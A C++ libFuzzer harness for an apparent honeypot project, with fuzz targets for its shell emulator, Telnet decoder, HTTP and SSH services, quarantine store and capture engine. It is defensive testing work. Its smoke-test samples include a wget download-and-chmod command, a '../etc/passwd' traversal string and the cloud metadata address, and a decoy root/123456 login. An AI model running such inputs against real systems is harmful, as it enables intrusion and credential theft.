// libFuzzer targets for every parser that touches attacker bytes.
//
// One file, one target per translation unit, selected at compile time by
// ARAPUCA_FUZZ_TARGET. Keeping them together makes it obvious that each one
// is the same shape: take bytes, feed the parser, assert nothing. A fuzz
// target does not check behaviour, it checks that hostile input cannot crash,
// hang, or read out of bounds.
//
// Two build modes:
//
//   With libFuzzer (clang plus the compiler runtime), this exposes
//   LLVMFuzzerTestOneInput and fuzzes.
//
//   Without it, a plain main() replays every file given on the command line.
//   That is what runs in CI on the committed corpus and on the crashes
//   directory, so a regression is caught by an ordinary build even where
//   libFuzzer is not available.

#include <arapuca/capture/address_policy.hpp>
#include <arapuca/capture/capture_engine.hpp>
#include <arapuca/capture/quarantine.hpp>
#include <arapuca/capture/virustotal.hpp>
#include <arapuca/core/config.hpp>
#include <arapuca/core/limits.hpp>
#include <arapuca/http/http_service.hpp>
#include <arapuca/http/request_record.hpp>
#include <arapuca/ssh/auth_policy.hpp>
#include <arapuca/ssh/command_line.hpp>
#include <arapuca/ssh/line_editor.hpp>
#include <arapuca/ssh/regex.hpp>
#include <arapuca/ssh/script.hpp>
#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/ssh_service.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>
#include <arapuca/telnet/device.hpp>
#include <arapuca/telnet/protocol.hpp>
#include <arapuca/util/redaction.hpp>

#include <nlohmann/json.hpp>

#include <arpa/inet.h>
#include <sys/socket.h>
#include <unistd.h>

#include <array>
#include <chrono>
#include <cstddef>
#include <cstdint>
#include <filesystem>
#include <memory>
#include <string>
#include <string_view>
#include <system_error>
#include <vector>

namespace {

/// The smallest filesystem a BusyBox login is plausible on: the multi-call
/// binary, a few applet links, and /etc/passwd. The device targets share
/// it, so the shell the fuzzer drives is the one a Telnet login builds.
[[maybe_unused]] arapuca::ssh::Vfs device_filesystem() {
    return arapuca::ssh::Vfs::from_yaml(
        "bin:\n  type: dir\n  children:\n"
        "    busybox: {type: file, elf: arm, size: 854332}\n"
        "    ls: {type: link, target: \"busybox\"}\n"
        "    cat: {type: link, target: \"busybox\"}\n"
        "    ps: {type: link, target: \"busybox\"}\n"
        "    sh: {type: link, target: \"busybox\"}\n"
        "    wget: {type: link, target: \"busybox\"}\n"
        "    tftp: {type: link, target: \"busybox\"}\n"
        "etc:\n  type: dir\n  children:\n"
        "    passwd:\n      type: file\n      content: \"root:x:0:0:root:/root:/bin/sh\\n\"\n"
        "tmp:\n  type: dir\n");
}

[[maybe_unused]] void fuzz_redaction(std::string_view input) {
    // The invariant that matters: whatever comes out must be serializable.
    // A throw here would be a remote denial of service, which is exactly what
    // this function exists to prevent.
    const auto result = arapuca::util::sanitize(input, 4096);
    const nlohmann::json value = result.text;
    (void)value.dump();
}

[[maybe_unused]] void fuzz_command_line(std::string_view input) {
    const auto parsed = arapuca::ssh::parse_command_line(input);
    for (const auto& segment : parsed.segments) {
        (void)segment.argv.size();
    }
    (void)arapuca::ssh::tokenize(input);
}

[[maybe_unused]] void fuzz_terminal_input(std::string_view input) {
    arapuca::ssh::LineEditor editor;
    for (const auto& step : editor.feed(input)) {
        (void)step.echo.size();
    }
}

[[maybe_unused]] void fuzz_vfs_path(std::string_view input) {
    // Split the input so both the working directory and the path argument are
    // attacker controlled, which is the real situation inside a session.
    const auto middle = input.size() / 2;
    const auto cwd = input.substr(0, middle);
    const auto path = input.substr(middle);

    const auto resolved = arapuca::ssh::Vfs::resolve(cwd, path);
    if (resolved.has_value()) {
        // No resolution may ever escape the virtual root or keep a dot dot.
        const std::string& value = *resolved;
        if (value.empty() || value.front() != '/' || value.find("/../") != std::string::npos) {
            __builtin_trap();
        }
    }
}

[[maybe_unused]] void fuzz_http_request(std::string_view input) {
    arapuca::http::RawRequest request;
    const auto third = input.size() / 3;
    request.method = std::string(input.substr(0, third));
    request.path = std::string(input.substr(third, third));
    request.body = std::string(input.substr(2 * third));
    request.headers = {{"User-Agent", request.method}, {"X-Test", request.path}};

    const auto summary = arapuca::http::summarize(request, 2048);
    (void)summary.detail.dump();
}

[[maybe_unused]] void fuzz_config(std::string_view input) {
    try {
        auto config = arapuca::core::Config::parse(std::string(input));
        (void)config.validate_and_clamp();
    } catch (const std::exception&) {
        // A clean failure is the contract for malformed configuration, so an
        // exception is a pass. What this target hunts for is the other
        // outcome: a crash, a hang, or a read out of bounds.
    }
}

[[maybe_unused]] void fuzz_address_policy(std::string_view input) {
    const auto verdict = arapuca::capture::classify_text(input);
    // Anything that is not a well formed global unicast address must be
    // refused. A parser that accepted garbage would be an SSRF bypass.
    (void)arapuca::capture::is_allowed(verdict);
}

[[maybe_unused]] void fuzz_shell(std::string_view input) {
    static const auto kRegistry = arapuca::ssh::CommandRegistry::standard();
    static const auto kBusyboxRegistry = arapuca::telnet::busybox_registry();
    static const auto kFilesystem = device_filesystem();

    // The first byte picks the persona and whether the shell is interactive,
    // so one corpus covers the exec path, the terminal and BusyBox ash. The
    // rest is fed twice: the second time continues any line the first left
    // open, which exercises the continuation prompt.
    if (input.empty()) {
        return;
    }
    const auto mode = static_cast<unsigned char>(input.front());
    input.remove_prefix(1);

    arapuca::ssh::ShellContext context;
    context.vfs = kFilesystem;
    context.interactive = (mode & 1U) != 0;
    context.persona =
        (mode & 2U) != 0 ? arapuca::ssh::Persona::Busybox : arapuca::ssh::Persona::Bash;
    std::unique_ptr<arapuca::ssh::Shell> shell;
    if (context.persona == arapuca::ssh::Persona::Busybox) {
        // A BusyBox shell is only ever reached through a login, so the
        // device session — its pids, its /proc entries, its clock — is
        // part of the entry point, and the fuzzer builds it that way.
        arapuca::telnet::start_device_session(context);
        shell = std::make_unique<arapuca::ssh::Shell>(kBusyboxRegistry, std::move(context));
    } else {
        shell = std::make_unique<arapuca::ssh::Shell>(kRegistry, std::move(context));
    }
    const auto first = shell->execute(input, (mode & 4U) != 0 ? input : std::string_view());
    if (first.output.size() > arapuca::ssh::Shell::kMaxOutputBytes ||
        first.error.size() > arapuca::ssh::Shell::kMaxOutputBytes ||
        first.urls.size() > arapuca::limits::kMaxUrlsPerLine) {
        __builtin_trap();
    }
    (void)shell->execute(input).output.size();
}

[[maybe_unused]] void fuzz_script(std::string_view input) {
    // The parser alone: either a tree or a SyntaxError, never anything else,
    // and the scanner the expander shares must stay inside the text.
    try {
        (void)arapuca::ssh::script::parse(input);
    } catch (const arapuca::ssh::script::SyntaxError&) {  // NOLINT(bugprone-empty-catch)
    }
    for (std::size_t i = 0; i < input.size() && i < 64; ++i) {
        try {
            if (arapuca::ssh::script::skip_unit(input, i) > input.size()) {
                __builtin_trap();
            }
        } catch (const arapuca::ssh::script::SyntaxError&) {  // NOLINT(bugprone-empty-catch)
        }
    }
}

[[maybe_unused]] void fuzz_regex(std::string_view input) {
    // First byte: flavour and case. Then the pattern up to the first newline,
    // and the text after it. A malformed pattern is a RegexError; anything
    // else, a crash or a match outside the text, is a finding.
    if (input.empty()) {
        return;
    }
    const auto flags = static_cast<unsigned char>(input.front());
    input.remove_prefix(1);
    const auto newline = input.find('\n');
    const std::string_view pattern = input.substr(0, newline);
    const std::string_view text =
        newline == std::string_view::npos ? std::string_view() : input.substr(newline + 1);
    try {
        const arapuca::ssh::Regex regex(pattern,
                                        (flags & 1U) != 0 ? arapuca::ssh::Regex::Flavor::Extended
                                                          : arapuca::ssh::Regex::Flavor::Basic,
                                        (flags & 2U) != 0);
        std::size_t spent = 0;
        const arapuca::ssh::Charge budget = [&spent](std::size_t units) {
            spent += units;
            return spent < 200000;
        };
        const auto match = regex.search(text, 0, budget);
        if (match && (match->begin() > match->end() || match->end() > text.size())) {
            __builtin_trap();
        }
    } catch (const arapuca::ssh::RegexError&) {  // NOLINT(bugprone-empty-catch)
    }
}

[[maybe_unused]] void fuzz_telnet_protocol(std::string_view input) {
    // Split the input into chunks, so a sequence straddling a recv boundary
    // is exercised the way it actually arrives off a socket. The invariant:
    // the decoder never crashes and never emits more response than the
    // negotiation cap allows.
    arapuca::telnet::Decoder decoder;
    std::size_t offset = 0;
    while (offset < input.size()) {
        const std::size_t step = (static_cast<unsigned char>(input[offset]) % 7) + 1;
        const auto chunk = input.substr(offset, step);
        const auto out = decoder.feed(chunk);
        (void)out.clean.size();
        (void)out.response.size();
        offset += chunk.size();
    }
    if (decoder.negotiations() > arapuca::limits::kMaxTelnetNegotiations) {
        __builtin_trap();
    }
}

[[maybe_unused]] void fuzz_device(std::string_view input) {
    // The camera as a Telnet login makes it: the BusyBox registry, the
    // device session (its pids, /proc entries and clock), and the input as
    // one command line. The applets that walk the camera — find, du, mount,
    // ps, the /proc files — are what this target reaches, through the same
    // entry point the service uses.
    static const auto kRegistry = arapuca::telnet::busybox_registry();
    static const auto kFilesystem = device_filesystem();

    arapuca::ssh::ShellContext context;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = kFilesystem;
    arapuca::telnet::start_device_session(context);
    arapuca::ssh::Shell shell(kRegistry, std::move(context));
    const auto result = shell.execute(input);
    if (result.output.size() > arapuca::ssh::Shell::kMaxOutputBytes ||
        result.error.size() > arapuca::ssh::Shell::kMaxOutputBytes ||
        result.urls.size() > arapuca::limits::kMaxUrlsPerLine) {
        __builtin_trap();
    }
}

[[maybe_unused]] void fuzz_busybox_applets(std::string_view input) {
    // The applet wrapper alone: the BusyBox registry without the device
    // session, one command per line, so a single input exercises many
    // option parsings — an unknown letter, an option with no value, too
    // few or too many operands — the code that turns GNU messages into
    // BusyBox's words.
    static const auto kRegistry = arapuca::telnet::busybox_registry();
    static const auto kFilesystem = device_filesystem();

    arapuca::ssh::ShellContext context;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.cwd = "/";
    context.vfs = kFilesystem;
    arapuca::ssh::Shell shell(kRegistry, std::move(context));
    std::size_t start = 0;
    while (start <= input.size()) {
        const auto newline = input.find('\n', start);
        const auto line = input.substr(
            start, newline == std::string_view::npos ? std::string_view::npos : newline - start);
        const auto result = shell.execute(line);
        if (result.output.size() > arapuca::ssh::Shell::kMaxOutputBytes ||
            result.error.size() > arapuca::ssh::Shell::kMaxOutputBytes) {
            __builtin_trap();
        }
        if (newline == std::string_view::npos) {
            break;
        }
        start = newline + 1;
    }
}

[[maybe_unused]] void fuzz_quarantine(std::string_view input) {
    // The zip writer and the dedup, with random bytes under a random name:
    // stored twice, so the second pass is the duplicate path, then asked
    // what the store holds and brought back under its caps. The store is
    // capped small and in a scratch directory, so a runaway input cannot
    // fill the disk.
    const auto dir = std::filesystem::temp_directory_path() /
                     ("arapuca-fuzz-quarantine-" + std::to_string(::getpid()));
    std::error_code ec;
    std::filesystem::create_directories(dir, ec);
    arapuca::capture::QuarantineConfig config;
    config.directory = dir;
    config.max_total_bytes = 1024 * 1024;
    config.max_files = 8;
    arapuca::capture::Quarantine quarantine(config);
    std::string name = input.empty() ? "sample" : std::string(input.substr(0, input.find('\n')));
    if (name.empty()) {
        name = "sample";
    }
    const auto first = quarantine.store(input, name);
    const auto second = quarantine.store(input, name);
    (void)first.sha256.size();
    (void)second.duplicate;
    (void)quarantine.holds(first.sha256);
    (void)quarantine.total_bytes();
    (void)quarantine.count();
    (void)quarantine.entries();
    (void)quarantine.enforce_limits();
    std::filesystem::remove_all(dir, ec);
}

[[maybe_unused]] void fuzz_virustotal(std::string_view input) {
    // A VirusTotal response body, as the client hands it to the parser: a
    // JSON document of any shape, including one that parses but has the
    // wrong types where numbers belong. A malformed body is a clean error
    // in production, never a crash, so the target mirrors the call site
    // and treats a JSON exception as a pass.
    try {
        const auto body = nlohmann::json::parse(input);
        const auto report = arapuca::capture::parse_file_report(body);
        (void)report.detections;
    } catch (const nlohmann::json::exception&) {  // NOLINT(bugprone-empty-catch)
    }
}

[[maybe_unused]] void fuzz_capture_engine(std::string_view input) {
    // The engine without the network: every URL is rebuilt on a blocked
    // host, so the downloader refuses before connecting and the target
    // exercises the queue, the worker, the event and the lookup handoff —
    // never an egress. A lookup asked for directly covers the same handoff
    // without a download behind it.
    const auto dir = std::filesystem::temp_directory_path() /
                     ("arapuca-fuzz-capture-" + std::to_string(::getpid()));
    std::error_code ec;
    std::filesystem::create_directories(dir, ec);
    arapuca::core::Config settings;
    settings.capture.enabled = true;
    settings.capture.quarantine_dir = dir;
    arapuca::core::EventBus bus(64);
    const arapuca::enrich::MitreMapper mitre;
    arapuca::capture::CaptureEngine engine(settings, bus, mitre);
    engine.set_drain_budget(std::chrono::milliseconds{100});

    arapuca::capture::CaptureJob refused;
    refused.url = "http://127.0.0.1/x";
    refused.session_id = "s1";
    refused.source_ip = "203.0.113.9";
    (void)engine.submit(std::move(refused));
    engine.start();
    std::size_t start = 0;
    int submitted = 0;
    while (start < input.size() && submitted < 4) {
        const auto newline = input.find('\n', start);
        const auto line = input.substr(
            start, newline == std::string_view::npos ? std::string_view::npos : newline - start);
        arapuca::capture::CaptureJob job;
        job.url = "http://169.254.169.254/" + std::string(line);
        job.session_id = "s1";
        job.source_ip = "203.0.113.9";
        (void)engine.submit(std::move(job));
        ++submitted;
        if (newline == std::string_view::npos) {
            break;
        }
        start = newline + 1;
    }
    arapuca::capture::CaptureJob origin;
    origin.url = "http://127.0.0.1/x";
    origin.session_id = "s1";
    origin.source_ip = "203.0.113.9";
    arapuca::capture::VtJob lookup{std::string(input.substr(0, 8)), std::move(origin)};
    engine.request_lookup(std::move(lookup));
    engine.stop();
    std::vector<arapuca::core::Event> events;
    (void)bus.consume(events, 64, std::chrono::milliseconds{10});
    std::filesystem::remove_all(dir, ec);
}

/// One TCP connection to a honeypot service on loopback: the bytes go out,
/// the write side is half-closed so the service sees the end of the input,
/// and whatever comes back is drained with a short timeout. The services
/// below are started once per process, so an input is one connection, not
/// one server.
[[maybe_unused]] void send_raw_bytes(std::uint16_t port, std::string_view bytes) {
    const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        return;
    }
    const timeval timeout{.tv_sec = 0, .tv_usec = 200000};
    (void)::setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    (void)::setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
    sockaddr_in address{};
    address.sin_family = AF_INET;
    address.sin_port = htons(port);
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (::connect(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) != 0) {
        (void)::close(fd);
        return;
    }
    std::size_t sent = 0;
    while (sent < bytes.size()) {
        const ssize_t written = ::send(fd, bytes.data() + sent, bytes.size() - sent, 0);
        if (written <= 0) {
            break;
        }
        sent += static_cast<std::size_t>(written);
    }
    (void)::shutdown(fd, SHUT_WR);
    std::array<char, 4096> buffer{};
    while (::recv(fd, buffer.data(), buffer.size(), 0) > 0) {
    }
    (void)::close(fd);
}

[[maybe_unused]] void fuzz_http_service(std::string_view input) {
    // The HTTP honeypot over the wire: request parsing, routing, decoy
    // lookup and the catch all, with whatever bytes an attacker sends —
    // including a request that never ends, which the half-close answers.
    struct Honeypot {
        Honeypot() {
            config_.sensor_name = "arapuca-fuzz";
            config_.http.port = 0;
            config_.http.max_body_recorded = 2048;
            arapuca::http::HttpDependencies deps;
            deps.config = &config_;
            deps.bus = &bus_;
            deps.mitre = &mitre_;
            deps.geo = &geo_;
            service_ = std::make_unique<arapuca::http::HttpService>(deps);
            service_->start();
        }

        [[nodiscard]] std::uint16_t port() const {
            return service_->port();
        }

        arapuca::core::Config config_;
        arapuca::core::EventBus bus_{4096};
        arapuca::enrich::MitreMapper mitre_;
        arapuca::enrich::GeoIp geo_;
        std::unique_ptr<arapuca::http::HttpService> service_;
    };

    static Honeypot honeypot;
    send_raw_bytes(honeypot.port(), input);
}

[[maybe_unused]] void fuzz_ssh_service(std::string_view input) {
    // The SSH honeypot over the wire: the handshake against arbitrary
    // bytes, and — when the bytes happen to speak SSH — the login and the
    // shell. The session timeout is short, so a connection that sends
    // nothing cannot hold a session thread past the next input.
    struct Honeypot {
        Honeypot() {
            key_dir_ = std::filesystem::temp_directory_path() /
                       ("arapuca-fuzz-ssh-" + std::to_string(::getpid()));
            std::filesystem::create_directories(key_dir_);
            config_.sensor_name = "arapuca-fuzz";
            config_.ssh.port = 0;
            config_.ssh.host_key = key_dir_ / "host_ed25519";
            config_.ssh.session_timeout = std::chrono::seconds{2};
            config_.ssh.max_sessions = 16;
            config_.ssh.max_sessions_per_ip = 8;
            auth_ = arapuca::ssh::AuthPolicy::from_yaml(
                "credentials:\n  - { username: \"root\", password: \"123456\" }\n");
            filesystem_ = device_filesystem();
            arapuca::ssh::SshDependencies deps;
            deps.config = &config_;
            deps.bus = &bus_;
            deps.registry = &registry_;
            deps.auth = &auth_;
            deps.filesystem = &filesystem_;
            deps.mitre = &mitre_;
            deps.geo = &geo_;
            deps.on_capture = [](arapuca::ssh::CaptureRequest) {};
            service_ = std::make_unique<arapuca::ssh::SshService>(std::move(deps));
            service_->start();
        }

        ~Honeypot() {
            service_->stop();
            std::error_code ec;
            std::filesystem::remove_all(key_dir_, ec);
        }

        [[nodiscard]] std::uint16_t port() const {
            return service_->port();
        }

        std::filesystem::path key_dir_;
        arapuca::core::Config config_;
        arapuca::core::EventBus bus_{4096};
        arapuca::ssh::CommandRegistry registry_ = arapuca::ssh::CommandRegistry::standard();
        arapuca::ssh::AuthPolicy auth_;
        arapuca::ssh::Vfs filesystem_;
        arapuca::enrich::MitreMapper mitre_;
        arapuca::enrich::GeoIp geo_;
        std::unique_ptr<arapuca::ssh::SshService> service_;
    };

    static Honeypot honeypot;
    send_raw_bytes(honeypot.port(), input);
}

void dispatch(const std::uint8_t* data, std::size_t size) {
    const std::string_view input(reinterpret_cast<const char*>(data), size);  // NOLINT
#if ARAPUCA_FUZZ_TARGET == 1
    fuzz_redaction(input);
#elif ARAPUCA_FUZZ_TARGET == 2
    fuzz_command_line(input);
#elif ARAPUCA_FUZZ_TARGET == 3
    fuzz_terminal_input(input);
#elif ARAPUCA_FUZZ_TARGET == 4
    fuzz_vfs_path(input);
#elif ARAPUCA_FUZZ_TARGET == 5
    fuzz_http_request(input);
#elif ARAPUCA_FUZZ_TARGET == 6
    fuzz_config(input);
#elif ARAPUCA_FUZZ_TARGET == 7
    fuzz_address_policy(input);
#elif ARAPUCA_FUZZ_TARGET == 8
    fuzz_shell(input);
#elif ARAPUCA_FUZZ_TARGET == 9
    fuzz_telnet_protocol(input);
#elif ARAPUCA_FUZZ_TARGET == 10
    fuzz_script(input);
#elif ARAPUCA_FUZZ_TARGET == 11
    fuzz_regex(input);
#elif ARAPUCA_FUZZ_TARGET == 12
    fuzz_device(input);
#elif ARAPUCA_FUZZ_TARGET == 13
    fuzz_busybox_applets(input);
#elif ARAPUCA_FUZZ_TARGET == 14
    fuzz_quarantine(input);
#elif ARAPUCA_FUZZ_TARGET == 15
    fuzz_virustotal(input);
#elif ARAPUCA_FUZZ_TARGET == 16
    fuzz_capture_engine(input);
#elif ARAPUCA_FUZZ_TARGET == 17
    fuzz_http_service(input);
#elif ARAPUCA_FUZZ_TARGET == 18
    fuzz_ssh_service(input);
#else
#error "ARAPUCA_FUZZ_TARGET must be set to a target number"
#endif
}

}  // namespace

#ifdef ARAPUCA_WITH_LIBFUZZER

extern "C" int LLVMFuzzerTestOneInput(const std::uint8_t* data, std::size_t size) {
    dispatch(data, size);
    return 0;
}

#else

#include "../support/read_file.hpp"

#include <iostream>
#include <vector>

/// Corpus replay. Every file named on the command line is fed to the target
/// once. This is what keeps the committed corpus and the crash regressions
/// exercised on builds without libFuzzer.
int main(int argc, char** argv) {
    int replayed = 0;
    for (int i = 1; i < argc; ++i) {
        const std::string bytes = arapuca::testing::read_whole_file(argv[i]);
        dispatch(reinterpret_cast<const std::uint8_t*>(bytes.data()), bytes.size());  // NOLINT
        ++replayed;
    }

    if (replayed == 0) {
        // No corpus given: run a small built in set so the binary is still a
        // meaningful smoke test on its own.
        for (const auto* sample : {"",
                                   "a",
                                   "cd /tmp; wget http://x/y && chmod +x y",
                                   "\x1b[A\x7f\x03",
                                   "../../../../etc/passwd",
                                   "169.254.169.254",
                                   "ssh:\n  port: 70000\n"}) {
            const std::string_view view(sample);
            dispatch(reinterpret_cast<const std::uint8_t*>(view.data()), view.size());  // NOLINT
        }
        replayed = 7;
    }

    std::cout << "replayed " << replayed << " input(s) without a crash\n";
    return 0;
}

#endif
